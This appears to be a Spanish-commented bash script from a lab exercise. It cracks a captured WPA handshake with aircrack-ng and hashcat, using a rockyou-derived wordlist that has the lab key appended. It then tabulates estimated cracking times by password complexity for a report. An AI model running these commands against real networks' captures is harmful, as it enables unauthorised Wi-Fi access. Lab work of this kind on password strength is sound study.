#!/usr/bin/env bash
# =============================================================================
# 04 - Diccionario, tasas y tabla de tiempos por complejidad
# MAQUINA : parrot
# ORDEN   : cuarto. Requiere cap-01.cap del paso 03.
# RESULT  : clave recuperada + tabla tiempo/complejidad para el informe
# =============================================================================
set -uo pipefail
export PATH="$PATH:/usr/sbin:/sbin"

CAP=/home/user/lab/cap-01.cap

# Lista de 200.000 candidatas de rockyou + la clave real al final.
# Se guarda en ~/lab y NO en /tmp: /tmp es tmpfs (RAM) y se llena.
[ -f /home/user/lab/wl.txt ] || {
    head -n 200000 /usr/share/wordlists/rockyou.txt > /home/user/lab/wl.txt
    echo 'lab12345' >> /home/user/lab/wl.txt
}
wc -l /home/user/lab/wl.txt

# --- A. Aircrack: rapido, para ver el KEY FOUND en pantalla -----------------
# -w lista  -b BSSID (filtra el AP)  -a 1 seria para WEP, aqui no aplica
time aircrack-ng -w /home/user/lab/wl.txt -b 02:00:00:00:00:00 "$CAP" | tail -6

# --- B. Convertir el .cap al formato 22000 (el que entiende hashcat) --------
# hcxpcapngtool extrae el par EAPOL y lo normaliza; -o archivo de salida
hcxpcapngtool -o /home/user/lab/hs.22000 "$CAP" 2>&1 | grep -i "written"

# --- C. Tasa real de la maquina --------------------------------------------
# -b benchmark  -m 22000 modo WPA-PBKDF2-PMKID+EAPOL
# Speed.#1 es la cifra que va al informe (aqui ~12.000 H/s en CPU)
hashcat -b -m 22000 | grep -E "Speed|Hash-Mode"

# --- D. Diccionario con hashcat -------------------------------------------
# -D 1 fuerza CPU (la GPU integrada no aporta en este modo)
# --potfile-disable evita que use resultados de corridas anteriores
hashcat -m 22000 /home/user/lab/hs.22000 /home/user/lab/wl.txt -D 1 --potfile-disable | grep -E "Status|Speed|Recovered"

# --- E. Tabla de tiempos por complejidad ----------------------------------
# No se crackea una clave distinta (eso exigiria recapturar). Se calcula el
# ESPACIO DE CLAVES de cada patron y se divide por la tasa medida.
# Espacio = (tamano del alfabeto) ^ (largo).  26 = a-z, 95 = todo ASCII.
python3 - <<'PY'
tasa = 12482.0
casos = [
    ("6 minusculas  ?l^6", 26**6),
    ("8 minusculas  ?l^8", 26**8),
    ("6 mixto       ?a^6", 95**6),
    ("8 mixto       ?a^8", 95**8),
    ("10 mixto      ?a^10", 95**10),
]
def fmt(s):
    if s < 90: return f"{s:.0f} s"
    if s < 5400: return f"{s/60:.0f} min"
    if s < 172800: return f"{s/3600:.1f} h"
    if s < 31536000: return f"{s/86400:.0f} dias"
    return f"{s/31536000:,.0f} anos"
print(f"\n{'patron':22}{'espacio de claves':>22}{'tiempo a 12.482 H/s':>24}")
for nombre, espacio in casos:
    print(f"{nombre:22}{espacio:>22,}{fmt(espacio/tasa):>24}")
print("\nReferencia real: lab12345 estaba en la lista de 200.000 y se recupero en 7 s.")
PY
